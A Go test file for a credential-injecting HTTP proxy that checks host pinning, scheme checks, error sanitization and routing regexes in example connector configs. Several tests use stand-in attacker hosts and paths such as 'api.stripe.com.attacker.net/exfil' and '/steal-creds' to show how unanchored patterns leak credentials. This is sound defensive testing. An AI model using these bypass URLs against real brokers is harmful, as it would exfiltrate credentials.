package http

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	gohttp "net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"regexp"
	"sync"
	"sync/atomic"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/cyberark/secretless-broker/internal/log"
	providererrors "github.com/cyberark/secretless-broker/internal/providers/errors"
	configv2 "github.com/cyberark/secretless-broker/pkg/secretless/config/v2"
	apilog "github.com/cyberark/secretless-broker/pkg/secretless/log"
	"github.com/cyberark/secretless-broker/pkg/secretless/plugin/connector"
	httpconnector "github.com/cyberark/secretless-broker/pkg/secretless/plugin/connector/http"
)

var _ httpconnector.Connector = &fakeConnector{}

// fakeConnector injects a credential header into the request.
type fakeConnector struct{}

func (f *fakeConnector) Connect(r *gohttp.Request, _ connector.CredentialValuesByID) error {
	r.Header.Set("Authorization", "Basic secret-credential")
	return nil
}

// TestUnmatchedRequest_RejectedWith403 verifies that requests which do not
// match any subservice's authenticateURLsMatching pattern are rejected with
// HTTP 403 and are not forwarded to the client-supplied destination.
func TestUnmatchedRequest_RejectedWith403(t *testing.T) {
	targetGotRequest := false
	target := httptest.NewServer(gohttp.HandlerFunc(func(w gohttp.ResponseWriter, r *gohttp.Request) {
		targetGotRequest = true
		w.WriteHeader(200)
	}))
	defer target.Close()

	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)

	logger := log.New(false)

	subservices := []Subservice{
		{
			ConnectorID: "basic_auth",
			Connector:   &fakeConnector{},
			RetrieveCredentials: func() (map[string][]byte, error) {
				return map[string][]byte{"username": []byte("user"), "password": []byte("pass")}, nil
			},
			AuthenticateURLsMatching: []*regexp.Regexp{
				regexp.MustCompile(`^https://api\.legitimate\.com`),
			},
		},
	}

	svc, err := NewProxyService(subservices, listener, logger)
	require.NoError(t, err)
	require.NoError(t, svc.Start())
	defer svc.Stop()

	proxyURL, _ := url.Parse("http://" + listener.Addr().String())
	client := &gohttp.Client{
		Transport: &gohttp.Transport{
			Proxy: gohttp.ProxyURL(proxyURL),
		},
	}

	resp, err := client.Get(target.URL + "/ssrf-pivot")
	require.NoError(t, err)
	defer resp.Body.Close()

	assert.Equal(t, 403, resp.StatusCode)
	assert.False(t, targetGotRequest, "unmatched request must not be forwarded")
}

// TestUpstreamURL_BlocksRequestToWrongHost verifies that when upstreamURL is
// configured, requests to a non-matching host are rejected with 403 and
// credentials are never injected or forwarded.
func TestUpstreamURL_BlocksRequestToWrongHost(t *testing.T) {
	// Set up a legitimate upstream server.
	legitimateURL, _ := url.Parse("http://api.legitimate.com:9999")

	// Set up an "attacker" server that should not receive any requests.
	attackerGotRequest := false
	attacker := httptest.NewServer(gohttp.HandlerFunc(func(w gohttp.ResponseWriter, r *gohttp.Request) {
		attackerGotRequest = true
		w.WriteHeader(200)
	}))
	defer attacker.Close()

	// Create a proxy service with upstreamURL pinned to the legitimate server.
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)

	logger := log.New(false)

	subservices := []Subservice{
		{
			ConnectorID: "basic_auth",
			Connector:   &fakeConnector{},
			RetrieveCredentials: func() (map[string][]byte, error) {
				return map[string][]byte{"username": []byte("user"), "password": []byte("pass")}, nil
			},
			AuthenticateURLsMatching: []*regexp.Regexp{regexp.MustCompile(".*")},
			UpstreamURL:              legitimateURL,
		},
	}

	svc, err := NewProxyService(subservices, listener, logger)
	require.NoError(t, err)
	require.NoError(t, svc.Start())
	defer svc.Stop()

	// Client sends a request to the attacker host via the proxy.
	proxyURL, _ := url.Parse("http://" + listener.Addr().String())
	client := &gohttp.Client{
		Transport: &gohttp.Transport{
			Proxy: gohttp.ProxyURL(proxyURL),
		},
	}

	resp, err := client.Get(attacker.URL + "/steal-creds")
	require.NoError(t, err)
	defer resp.Body.Close()

	assert.Equal(t, 403, resp.StatusCode)
	assert.False(t, attackerGotRequest, "attacker server must NOT receive the request")
}

// TestUpstreamURL_BlocksRequestWithWrongScheme verifies that a request using
// the correct host but wrong scheme (http vs https) is rejected with 403 and
// credentials are never injected or forwarded. This guards against
// scheme-downgrade attacks where an attacker sends http:// to a service
// configured for https://, aiming to observe credentials in plaintext transit.
func TestUpstreamURL_BlocksRequestWithWrongScheme(t *testing.T) {
	// Set up a server that must NOT receive any request.
	attackerGotRequest := false
	attacker := httptest.NewServer(gohttp.HandlerFunc(func(w gohttp.ResponseWriter, r *gohttp.Request) {
		attackerGotRequest = true
		w.WriteHeader(200)
	}))
	defer attacker.Close()

	// upstreamURL uses https:// for the same host:port as the attacker server.
	// The client will send http://, triggering the scheme mismatch check.
	attackerURL, _ := url.Parse(attacker.URL)
	httpsUpstream, _ := url.Parse("https://" + attackerURL.Host)

	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)

	logger := log.New(false)

	subservices := []Subservice{
		{
			ConnectorID: "basic_auth",
			Connector:   &fakeConnector{},
			RetrieveCredentials: func() (map[string][]byte, error) {
				return map[string][]byte{"username": []byte("user"), "password": []byte("pass")}, nil
			},
			AuthenticateURLsMatching: []*regexp.Regexp{regexp.MustCompile(".*")},
			UpstreamURL:              httpsUpstream,
		},
	}

	svc, err := NewProxyService(subservices, listener, logger)
	require.NoError(t, err)
	require.NoError(t, svc.Start())
	defer svc.Stop()

	// Client sends http:// (wrong scheme) to the correct host via the proxy.
	proxyURL, _ := url.Parse("http://" + listener.Addr().String())
	client := &gohttp.Client{
		Transport: &gohttp.Transport{
			Proxy: gohttp.ProxyURL(proxyURL),
		},
	}

	resp, err := client.Get(attacker.URL + "/steal-creds") // http:// scheme
	require.NoError(t, err)
	defer resp.Body.Close()

	assert.Equal(t, 403, resp.StatusCode)
	assert.False(t, attackerGotRequest, "attacker server must NOT receive the request")
}

// TestUpstreamURL_AllowsRequestToCorrectHost verifies that requests targeting
// the configured upstream host are forwarded with credentials injected.
func TestUpstreamURL_AllowsRequestToCorrectHost(t *testing.T) {
	// Set up the legitimate upstream server.
	var receivedAuth string
	var receivedPath string
	legitimate := httptest.NewServer(gohttp.HandlerFunc(func(w gohttp.ResponseWriter, r *gohttp.Request) {
		receivedAuth = r.Header.Get("Authorization")
		receivedPath = r.URL.Path
		w.WriteHeader(200)
	}))
	defer legitimate.Close()

	legitimateURL, _ := url.Parse(legitimate.URL)

	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)

	logger := log.New(false)

	subservices := []Subservice{
		{
			ConnectorID: "basic_auth",
			Connector:   &fakeConnector{},
			RetrieveCredentials: func() (map[string][]byte, error) {
				return map[string][]byte{"username": []byte("user"), "password": []byte("pass")}, nil
			},
			AuthenticateURLsMatching: []*regexp.Regexp{regexp.MustCompile(".*")},
			UpstreamURL:              legitimateURL,
		},
	}

	svc, err := NewProxyService(subservices, listener, logger)
	require.NoError(t, err)
	require.NoError(t, svc.Start())
	defer svc.Stop()

	// Client sends a request to the correct host via the proxy.
	proxyURL, _ := url.Parse("http://" + listener.Addr().String())
	client := &gohttp.Client{
		Transport: &gohttp.Transport{
			Proxy: gohttp.ProxyURL(proxyURL),
		},
	}

	resp, err := client.Get(legitimate.URL + "/v1/charges")
	require.NoError(t, err)
	defer resp.Body.Close()

	assert.Equal(t, 200, resp.StatusCode)
	assert.Equal(t, "Basic secret-credential", receivedAuth)
	assert.Equal(t, "/v1/charges", receivedPath)
}

// TestWithoutUpstreamURL_AttackerReceivesCredentials demonstrates that
// without upstreamURL, credentials are sent to whatever
// host the client specifies.
func TestWithoutUpstreamURL_AttackerReceivesCredentials(t *testing.T) {
	// Set up an "attacker" server.
	var attackerReceivedAuth string
	attacker := httptest.NewServer(gohttp.HandlerFunc(func(w gohttp.ResponseWriter, r *gohttp.Request) {
		attackerReceivedAuth = r.Header.Get("Authorization")
		w.WriteHeader(200)
	}))
	defer attacker.Close()

	// Create a proxy service without upstreamURL.
	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)

	logger := log.New(false)

	subservices := []Subservice{
		{
			ConnectorID: "basic_auth",
			Connector:   &fakeConnector{},
			RetrieveCredentials: func() (map[string][]byte, error) {
				return map[string][]byte{"username": []byte("user"), "password": []byte("pass")}, nil
			},
			AuthenticateURLsMatching: []*regexp.Regexp{regexp.MustCompile(".*")},
			// UpstreamURL is nil
		},
	}

	svc, err := NewProxyService(subservices, listener, logger)
	require.NoError(t, err)
	require.NoError(t, svc.Start())
	defer svc.Stop()

	// Client sends a request to the attacker host via the proxy.
	proxyURL, _ := url.Parse("http://" + listener.Addr().String())
	client := &gohttp.Client{
		Transport: &gohttp.Transport{
			Proxy: gohttp.ProxyURL(proxyURL),
		},
	}

	resp, err := client.Get(attacker.URL + "/exfiltrate")
	require.NoError(t, err)
	defer resp.Body.Close()

	assert.Equal(t, "Basic secret-credential", attackerReceivedAuth)
}

// =============================================================================
// CredentialFetchError response tests
// =============================================================================

// recordingConnector records whether Connect was reached.
type recordingConnector struct{ called atomic.Bool }

func (c *recordingConnector) Connect(_ *gohttp.Request, _ connector.CredentialValuesByID) error {
	c.called.Store(true)
	return nil
}

type credentialFailureProxy struct {
	client      *gohttp.Client
	targetURL   string
	upstreamHit *atomic.Bool
	connector   *recordingConnector
}

func startCredentialFailureProxy(
	t *testing.T,
	retrieve func() (map[string][]byte, error),
) *credentialFailureProxy {
	t.Helper()
	return startProxyWith(t, retrieve, nil, log.New(false))
}

// syncBuffer is a goroutine-safe buffer for capturing server-side logs.
type syncBuffer struct {
	mu  sync.Mutex
	buf bytes.Buffer
}

func (b *syncBuffer) Write(p []byte) (int, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.Write(p)
}

func (b *syncBuffer) String() string {
	b.mu.Lock()
	defer b.mu.Unlock()
	return b.buf.String()
}

// newLogCapture returns a logger with debug disabled and the buffer it writes to,
// so tests show that the entries are visible without DEBUG.
func newLogCapture() (apilog.Logger, *syncBuffer) {
	buf := &syncBuffer{}
	return log.NewWithOptions(buf, "test", false), buf
}

// failingConnector always fails to authenticate the request.
type failingConnector struct{ err error }

func (c *failingConnector) Connect(_ *gohttp.Request, _ connector.CredentialValuesByID) error {
	return c.err
}

// startProxyWith starts a proxy whose single subservice uses retrieve for
// credentials. If conn is nil a recordingConnector is used.
func startProxyWith(
	t *testing.T,
	retrieve func() (map[string][]byte, error),
	conn httpconnector.Connector,
	logger apilog.Logger,
) *credentialFailureProxy {
	t.Helper()

	p := &credentialFailureProxy{
		upstreamHit: &atomic.Bool{},
		connector:   &recordingConnector{},
	}

	if conn == nil {
		conn = p.connector
	}

	upstream := httptest.NewServer(gohttp.HandlerFunc(func(w gohttp.ResponseWriter, _ *gohttp.Request) {
		p.upstreamHit.Store(true)
		w.WriteHeader(200)
	}))
	t.Cleanup(upstream.Close)

	listener, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)

	svc, err := NewProxyService(
		[]Subservice{
			{
				ConnectorID:              "fake",
				Connector:                conn,
				RetrieveCredentials:      retrieve,
				AuthenticateURLsMatching: []*regexp.Regexp{regexp.MustCompile(".*")},
			},
		},
		listener,
		logger,
	)
	require.NoError(t, err)
	require.NoError(t, svc.Start())
	t.Cleanup(func() { _ = svc.Stop() })

	proxyURL, err := url.Parse("http://" + listener.Addr().String())
	require.NoError(t, err)
	transport := &gohttp.Transport{Proxy: gohttp.ProxyURL(proxyURL)}
	t.Cleanup(transport.CloseIdleConnections)

	p.client = &gohttp.Client{Transport: transport}
	p.targetURL = upstream.URL + "/resource"
	return p
}

// get fails the test on any transport error, which is how a TCP reset
// ("connection reset by peer") would surface to the caller.
func (p *credentialFailureProxy) get(t *testing.T) (*gohttp.Response, []byte) {
	t.Helper()

	resp, err := p.client.Get(p.targetURL)
	require.NoError(t, err)
	defer resp.Body.Close()

	body, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	return resp, body
}

func decodeCredentialFetchErrorBody(t *testing.T, body []byte) map[string]string {
	t.Helper()

	var got map[string]string
	require.NoError(t, json.Unmarshal(body, &got), "body must be a JSON object: %q", body)
	return got
}

func newTestCredentialFetchError(code providererrors.CredentialFetchCode) *providererrors.CredentialFetchError {
	return &providererrors.CredentialFetchError{
		Code:        code,
		Provider:    "conjur",
		ServiceName: "github-api",
		Message:     "Conjur is unreachable — check your VPN and the appliance URL in .conjurrc",
	}
}

func TestCredentialFetchStatus(t *testing.T) {
	cases := []struct {
		code providererrors.CredentialFetchCode
		want int
	}{
		{providererrors.ErrRetrieveFailed, 502},
		{providererrors.ErrAuthFailed, 502},
		{providererrors.ErrCredentialMissing, 404},
		{providererrors.ErrConfigInvalid, 503},
		{providererrors.CredentialFetchCode("not_a_declared_code"), 500},
		{providererrors.CredentialFetchCode(""), 500},
	}
	for _, tc := range cases {
		t.Run(string(tc.code), func(t *testing.T) {
			assert.Equal(t, tc.want, credentialFetchStatus(tc.code))
		})
	}
}

// TestCredentialFetchError_HTTPResponse is the connector-level part of CT-17
// (end to end in proxyservice): a CredentialFetchError from credential
// retrieval reaches the client as a non-200 JSON response carrying provider,
// serviceName, code and the remediation message (CNJR-15653), and the request
// is never forwarded.
func TestCredentialFetchError_HTTPResponse(t *testing.T) {
	cases := []struct {
		code       providererrors.CredentialFetchCode
		wantStatus int
	}{
		{providererrors.ErrRetrieveFailed, 502},
		{providererrors.ErrAuthFailed, 502},
		{providererrors.ErrCredentialMissing, 404},
		{providererrors.ErrConfigInvalid, 503},
		{providererrors.CredentialFetchCode("not_a_declared_code"), 500},
	}
	for _, tc := range cases {
		t.Run(string(tc.code), func(t *testing.T) {
			cfe := newTestCredentialFetchError(tc.code)
			p := startProxyWith(t, func() (map[string][]byte, error) {
				return nil, cfe
			}, nil, log.New(false))

			resp, body := p.get(t)

			assert.Equal(t, tc.wantStatus, resp.StatusCode)
			assert.Equal(t, "application/json", resp.Header.Get("Content-Type"))
			assert.Equal(t, "nosniff", resp.Header.Get("X-Content-Type-Options"))
			assert.Equal(t, map[string]string{
				"provider":    cfe.Provider,
				"serviceName": cfe.ServiceName,
				"code":        string(cfe.Code),
				"message":     cfe.Message,
			}, decodeCredentialFetchErrorBody(t, body))
			assert.False(t, p.connector.called.Load(), "connector must not run without credentials")
			assert.False(t, p.upstreamHit.Load(), "request must not be forwarded upstream")
		})
	}
}

// TestCredentialFetchError_WrappedShapes covers the error shapes the Resolver
// can produce once it preserves typed errors (CNJR-15652).
func TestCredentialFetchError_WrappedShapes(t *testing.T) {
	cfe := newTestCredentialFetchError(providererrors.ErrRetrieveFailed)
	other := newTestCredentialFetchError(providererrors.ErrConfigInvalid)
	other.ServiceName = "other-service"

	cases := []struct {
		name            string
		err             error
		wantStatus      int
		wantServiceName string
	}{
		{"bare", cfe, 502, cfe.ServiceName},
		{"fmt.Errorf %w", fmt.Errorf("resolving credentials: %w", cfe), 502, cfe.ServiceName},
		{
			"errors.Join with untyped error",
			errors.Join(errors.New("ERROR: Resolving credentials from provider 'env' failed"), cfe),
			502,
			cfe.ServiceName,
		},
		{"errors.Join of two typed errors uses the first", errors.Join(cfe, other), 502, cfe.ServiceName},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			p := startCredentialFailureProxy(t, func() (map[string][]byte, error) {
				return nil, tc.err
			})

			resp, body := p.get(t)

			assert.Equal(t, tc.wantStatus, resp.StatusCode)
			assert.Equal(t, "application/json", resp.Header.Get("Content-Type"))
			assert.Equal(t, tc.wantServiceName, decodeCredentialFetchErrorBody(t, body)["serviceName"])
		})
	}
}

// TestCredentialFetchError_TypedNil guards against a nil *CredentialFetchError
// stored in an error interface, which errors.As still matches.
func TestCredentialFetchError_TypedNil(t *testing.T) {
	var nilCFE *providererrors.CredentialFetchError

	cases := []struct {
		name string
		err  error
	}{
		{"bare", nilCFE},
		{"errors.Join", errors.Join(errors.New("other failure"), nilCFE)},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			p := startCredentialFailureProxy(t, func() (map[string][]byte, error) {
				return nil, tc.err
			})

			resp, body := p.get(t)

			assert.Equal(t, 500, resp.StatusCode)
			assert.Equal(t, "credential fetch failed\n", string(body))
			assert.False(t, p.connector.called.Load())
			assert.False(t, p.upstreamHit.Load())
		})
	}
}

// TestCredentialFetchError_NoCredentialLeak covers the Resolver returning
// partially resolved credentials alongside the error.
func TestCredentialFetchError_NoCredentialLeak(t *testing.T) {
	const secretValue = "s3cr3t-value"
	resolved := []byte(secretValue)

	p := startCredentialFailureProxy(t, func() (map[string][]byte, error) {
		return map[string][]byte{"token": resolved}, newTestCredentialFetchError(providererrors.ErrAuthFailed)
	})

	resp, body := p.get(t)

	assert.Equal(t, 502, resp.StatusCode)
	assert.NotContains(t, string(body), secretValue)
	for name, values := range resp.Header {
		for _, v := range values {
			assert.NotContains(t, v, secretValue, "header %q", name)
		}
	}
	assert.Equal(t, make([]byte, len(secretValue)), resolved, "partial credentials must be zeroized")
	assert.False(t, p.upstreamHit.Load())
}

func TestCredentialFetchError_RepeatedRequests_NoReset(t *testing.T) {
	cfe := newTestCredentialFetchError(providererrors.ErrRetrieveFailed)
	p := startCredentialFailureProxy(t, func() (map[string][]byte, error) {
		return nil, cfe
	})

	for i := 0; i < 2; i++ {
		resp, body := p.get(t)

		assert.Equal(t, 502, resp.StatusCode, "request %d", i)
		assert.Equal(t, string(cfe.Code), decodeCredentialFetchErrorBody(t, body)["code"], "request %d", i)
	}
}

// TestNonCredentialFetchError_Sanitized verifies that errors from providers
// that do not return CredentialFetchError are replaced by a generic message
// and logged server-side at ERROR.
func TestNonCredentialFetchError_Sanitized(t *testing.T) {
	err := errors.New("ERROR: Resolving credentials from provider 'env' failed: env cannot find environment variable 'TOKEN'")
	logger, logs := newLogCapture()
	p := startProxyWith(t, func() (map[string][]byte, error) {
		return nil, err
	}, nil, logger)

	resp, body := p.get(t)

	assert.Equal(t, 500, resp.StatusCode)
	assert.Equal(t, "text/plain; charset=utf-8", resp.Header.Get("Content-Type"))
	assert.Equal(t, "credential fetch failed\n", string(body))
	assert.Contains(t, logs.String(), err.Error())
	assert.False(t, p.connector.called.Load())
	assert.False(t, p.upstreamHit.Load())
}

// TestConnectorConnectError_Sanitized verifies that an error from the
// Connector is not exposed to the client.
func TestConnectorConnectError_Sanitized(t *testing.T) {
	err := errors.New("vault token s.abc123SECRET rejected by https://vault.internal:8200")
	logger, logs := newLogCapture()
	p := startProxyWith(t, func() (map[string][]byte, error) {
		return map[string][]byte{"k": []byte("v")}, nil
	}, &failingConnector{err: err}, logger)

	resp, body := p.get(t)

	assert.Equal(t, 500, resp.StatusCode)
	assert.Equal(t, "text/plain; charset=utf-8", resp.Header.Get("Content-Type"))
	assert.Equal(t, "failed to prepare upstream request\n", string(body))
	assert.NotContains(t, string(body), "abc123SECRET")
	assert.Contains(t, logs.String(), err.Error())
	assert.False(t, p.upstreamHit.Load())
}

// TestRoundTripError_Sanitized verifies that an upstream transport error
// (which embeds the upstream address) is not exposed to the client.
func TestRoundTripError_Sanitized(t *testing.T) {
	logger, logs := newLogCapture()
	p := startProxyWith(t, func() (map[string][]byte, error) {
		return map[string][]byte{"k": []byte("v")}, nil
	}, nil, logger)

	// Point the request at a port nothing listens on.
	closed, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	addr := closed.Addr().String()
	require.NoError(t, closed.Close())
	p.targetURL = "http://" + addr + "/resource"

	resp, body := p.get(t)

	assert.Equal(t, 503, resp.StatusCode)
	assert.Equal(t, "text/plain; charset=utf-8", resp.Header.Get("Content-Type"))
	assert.Equal(t, "upstream connection failed\n", string(body))
	assert.NotContains(t, string(body), addr)
	assert.Contains(t, logs.String(), addr)
}

// =============================================================================
// normalizeHost tests
// =============================================================================

// TestNormalizeHost_UnitCases verifies the normalizeHost helper in isolation:
// default ports are appended when absent, explicit ports are left unchanged,
// and the two forms of the same address compare equal.
func TestNormalizeHost_UnitCases(t *testing.T) {
	cases := []struct {
		host     string
		scheme   string
		expected string
	}{
		// HTTPS default port
		{
			"api.example.com",
			"https",
			"api.example.com:443",
		},
		{
			"api.example.com:443",
			"https",
			"api.example.com:443",
		},
		// HTTP default port
		{
			"api.example.com",
			"http",
			"api.example.com:80",
		},
		{
			"api.example.com:80",
			"http",
			"api.example.com:80",
		},
		// Non-default explicit port — left unchanged
		{
			"api.example.com:8443",
			"https",
			"api.example.com:8443",
		},
		{
			"api.example.com:8080",
			"http",
			"api.example.com:8080",
		},
		// Unknown scheme — no port appended
		{
			"api.example.com",
			"ftp",
			"api.example.com",
		},
	}
	for _, tc := range cases {
		got := normalizeHost(tc.host, tc.scheme)
		if got != tc.expected {
			t.Errorf("normalizeHost(%q, %q) = %q; want %q", tc.host, tc.scheme, got, tc.expected)
		}
	}
}

// =============================================================================
// Example config routing tests
// =============================================================================
//
// The tests below verify that the authenticateURLsMatching patterns in the
// example generic connector configs behave correctly: matching the intended
// upstream URL and (for specific-host patterns) rejecting crafted bypass URLs.
//
// No external network connections are made. Config files are loaded from
// examples/generic_connector_configs/ relative to this package directory.
//
// exampleConfigDir is the path to the example generic connector configs.
const exampleConfigDir = "../../../../examples/generic_connector_configs"

// configRoutingCase defines routing assertions for one service in an example config.
type configRoutingCase struct {
	file        string // filename under exampleConfigDir
	service     string // service name within the config
	goodURL     string // URL the pattern MUST match
	bypassURL   string // URL the pattern MUST NOT match; (empty = skip)
	upstreamURL string // expected upstreamURL value (scheme://host) asserted by TestExampleConfigs_UpstreamURLRequired
}

// configRoutingCases is the authoritative table of expected routing behavior.
var configRoutingCases = []configRoutingCase{
	// Patterns missing a $ end-anchor — bypassable via subdomain suffix attack.
	// e.g. ^http[s]*\/api\.stripe\.com* has no $ so "api.stripe.com.attacker.net" matches.
	{
		file:        "stripe_secretless.yml",
		service:     "stripe",
		goodURL:     "https://api.stripe.com/v1/charges",
		bypassURL:   "http://api.stripe.com.attacker.net/exfil",
		upstreamURL: "https://api.stripe.com",
	},
	{
		file:        "stripe_secretless.yml",
		service:     "stripe-account",
		goodURL:     "https://api.stripe.com/v1/charges",
		upstreamURL: "https://api.stripe.com",
	},
	{
		file:        "stripe_secretless.yml",
		service:     "stripe-idempotency",
		goodURL:     "https://api.stripe.com/v1/charges",
		upstreamURL: "https://api.stripe.com",
	},
	{
		file:        "stripe_secretless.yml",
		service:     "stripe-account-idempotency",
		goodURL:     "https://api.stripe.com/v1/charges",
		upstreamURL: "https://api.stripe.com",
	},
	{
		file:        "github_secretless.yml",
		service:     "github",
		goodURL:     "https://api.github.com/repos/user/repo",
		bypassURL:   "http://api.github.attacker.net/exfil",
		upstreamURL: "https://api.github.com",
	},
	{
		file:        "sendgrid_secretless.yml",
		service:     "generic-oauth2",
		goodURL:     "https://api.sendgrid.com/v3/mail/send",
		bypassURL:   "http://api.sendgrid.com.attacker.net/exfil",
		upstreamURL: "https://api.sendgrid.com",
	},
	{
		file:        "twitter_secretless.yml",
		service:     "twitter-oauth2",
		goodURL:     "https://api.twitter.com/2/tweets",
		bypassURL:   "http://api.twitter.com.attacker.net/exfil",
		upstreamURL: "https://api.twitter.com",
	},
	{
		file:        "twitter_secretless.yml",
		service:     "twitter-oauth1",
		goodURL:     "https://api.twitter.com/1.1/statuses/update.json",
		upstreamURL: "https://api.twitter.com",
	},
	// Patterns with properly escaped host and anchored path — NOT host-bypassable via regex.
	// slack: slack\.com\/api* — host portion cannot be substituted; the .com is not a suffix.
	// papertrail: papertrailapp\.com\/api\/v1\/ — specific enough that no attacker host satisfies it.
	// Both still need upstreamURL; without it the broker is still exposed.
	{
		file:        "slack_secretless.yml",
		service:     "slack-form-urlencoded",
		goodURL:     "https://slack.com/api/chat.postMessage",
		upstreamURL: "https://slack.com",
	},
	{
		file:        "slack_secretless.yml",
		service:     "slack-json",
		goodURL:     "https://slack.com/api/chat.postMessage",
		upstreamURL: "https://slack.com",
	},
	{
		file:        "papertrail_secretless.yml",
		service:     "papertrail-token",
		goodURL:     "https://papertrailapp.com/api/v1/events.json",
		upstreamURL: "https://papertrailapp.com",
	},
	{
		file:        "papertrail_secretless.yml",
		service:     "papertrail-basic",
		goodURL:     "https://papertrailapp.com/api/v1/events.json",
		upstreamURL: "https://papertrailapp.com",
	},

	// Broad patterns — no bypassURL.
	{
		file:        "datadog_secretless.yml",
		service:     "datadog-client",
		goodURL:     "https://api.datadoghq.com/api/v1/check_run",
		upstreamURL: "https://api.datadoghq.com",
	},
	{
		file:        "datadog_secretless.yml",
		service:     "datadog-application",
		goodURL:     "https://api.datadoghq.com/api/v1/check_run",
		upstreamURL: "https://api.datadoghq.com",
	},
	{
		file:        "splunk_secretless.yml",
		service:     "splunk",
		goodURL:     "https://splunk.example.com/services/collector",
		upstreamURL: "https://splunk.example.com",
	},
	{
		file:        "new_relic_secretless.yml",
		service:     "new-relic",
		goodURL:     "https://api.newrelic.com/v2/applications.json",
		upstreamURL: "https://api.newrelic.com",
	},
	{
		file:        "google_maps_secretless.yml",
		service:     "google",
		goodURL:     "https://maps.googleapis.com/maps/api/geocode/json",
		upstreamURL: "https://maps.googleapis.com",
	},
	{
		file:        "elasticsearch_secretless.yml",
		service:     "token-service",
		goodURL:     "https://elasticsearch.example.com/_search",
		upstreamURL: "https://elasticsearch.example.com",
	},
	{
		file:        "elasticsearch_secretless.yml",
		service:     "api-key-service",
		goodURL:     "https://elasticsearch.example.com/_search",
		upstreamURL: "https://elasticsearch.example.com",
	},
	{
		file:        "sentry_secretless.yml",
		service:     "sentry-oauth",
		goodURL:     "https://sentry.io/api/0/projects/",
		upstreamURL: "https://sentry.io",
	},
	{
		file:        "loggly_secretless.yml",
		service:     "loggy-token",
		goodURL:     "https://logs-01.loggly.com/inputs/TOKEN/tag/http/",
		upstreamURL: "https://logs-01.loggly.com",
	},
	{
		file:        "loggly_secretless.yml",
		service:     "loggy-basic",
		goodURL:     "https://logs-01.loggly.com/inputs/TOKEN/tag/http/",
		upstreamURL: "https://logs-01.loggly.com",
	},
	{
		file:        "logentries_secretless.yml",
		service:     "logentries",
		goodURL:     "https://data.logentries.com/",
		upstreamURL: "https://data.logentries.com",
	},
	{
		file:        "service_now_secretless.yml",
		service:     "generic-oauth2",
		goodURL:     "https://instance.service-now.com/api/now/table/incident",
		upstreamURL: "https://instance.service-now.com",
	},
	{
		file:        "tableau_secretless.yml",
		service:     "tableau",
		goodURL:     "https://tableau.example.com/api/2.4/auth/signin",
		upstreamURL: "https://tableau.example.com",
	},
	{
		file:        "docker_registry_secretless.yml",
		service:     "docker-registry",
		goodURL:     "https://registry-1.docker.io/v2/",
		upstreamURL: "https://registry-1.docker.io",
	},
	{
		file:        "oauth2_secretless.yml",
		service:     "generic-oauth2",
		goodURL:     "https://api.example.com/resource",
		upstreamURL: "https://api.example.com",
	},
	{
		file:        "instagram_secretless.yml",
		service:     "instagram-oauth2",
		goodURL:     "https://graph.instagram.com/me",
		upstreamURL: "https://graph.instagram.com",
	},
	{
		file:        "dropbox_secretless.yml",
		service:     "dropbox-basic",
		goodURL:     "https://api.dropboxapi.com/2/files/list_folder",
		upstreamURL: "https://api.dropboxapi.com",
	},
	{
		file:        "dropbox_secretless.yml",
		service:     "dropbox-oauth2",
		goodURL:     "https://api.dropboxapi.com/2/files/list_folder",
		upstreamURL: "https://api.dropboxapi.com",
	},
	{
		file:        "dropbox_secretless.yml",
		service:     "dropbox-api-arg",
		goodURL:     "https://api.dropboxapi.com/2/files/download",
		upstreamURL: "https://api.dropboxapi.com",
	},
	{
		file:        "full_contact_secretless.yml",
		service:     "full-contact-oauth2",
		goodURL:     "https://api.fullcontact.com/v3/contacts.search",
		upstreamURL: "https://api.fullcontact.com",
	},
	{
		file:        "full_contact_secretless.yml",
		service:     "full-contact-api-key",
		goodURL:     "https://api.fullcontact.com/v3/contacts.search",
		upstreamURL: "https://api.fullcontact.com",
	},
	{
		file:        "mailchimp_secretless.yml",
		service:     "mailchimp-basic-auth",
		goodURL:     "https://us1.api.mailchimp.com/3.0/lists",
		upstreamURL: "https://us1.api.mailchimp.com",
	},
	{
		file:        "mailchimp_secretless.yml",
		service:     "mailchimp-oauth2",
		goodURL:     "https://us1.api.mailchimp.com/3.0/lists",
		upstreamURL: "https://us1.api.mailchimp.com",
	},
	{
		file:        "twilio_secretless.yml",
		service:     "twilio",
		goodURL:     "https://api.twilio.com/2010-04-01/Accounts/",
		upstreamURL: "https://api.twilio.com",
	},
	{
		file:        "jfrog_artifactory_secretless.yml",
		service:     "jfrog-basic-authentication",
		goodURL:     "https://mycompany.jfrog.io/artifactory/api/",
		upstreamURL: "https://mycompany.jfrog.io",
	},
	{
		file:        "jfrog_artifactory_secretless.yml",
		service:     "jfrog-apikey",
		goodURL:     "https://mycompany.jfrog.io/artifactory/api/",
		upstreamURL: "https://mycompany.jfrog.io",
	},
	{
		file:        "jfrog_artifactory_secretless.yml",
		service:     "jfrog-oauth",
		goodURL:     "https://mycompany.jfrog.io/artifactory/api/",
		upstreamURL: "https://mycompany.jfrog.io",
	},
	{
		file:        "oauth1_secretless.yml",
		service:     "generic-oauth1",
		goodURL:     "https://api.example.com/1.0/resource",
		upstreamURL: "https://api.example.com",
	},
}

// loadExampleHTTPConfig parses an example config file and returns the
// compiled HTTPConfig for the named service. Fails the test immediately on
// any parse error.
//
// Note: configv2.NewHTTPConfig currently panics on invalid regexp syntax
// instead of returning an error (a known bug). None of the current example
// configs trigger this, but fixing that panic-to-error is a prerequisite for
// safe future use of this helper.
func loadExampleHTTPConfig(t *testing.T, filename, serviceName string) *configv2.HTTPConfig {
	t.Helper()
	data, err := os.ReadFile(exampleConfigDir + "/" + filename)
	require.NoError(t, err, "reading %s", filename)

	cfg, err := configv2.NewConfig(data)
	require.NoError(t, err, "parsing %s", filename)

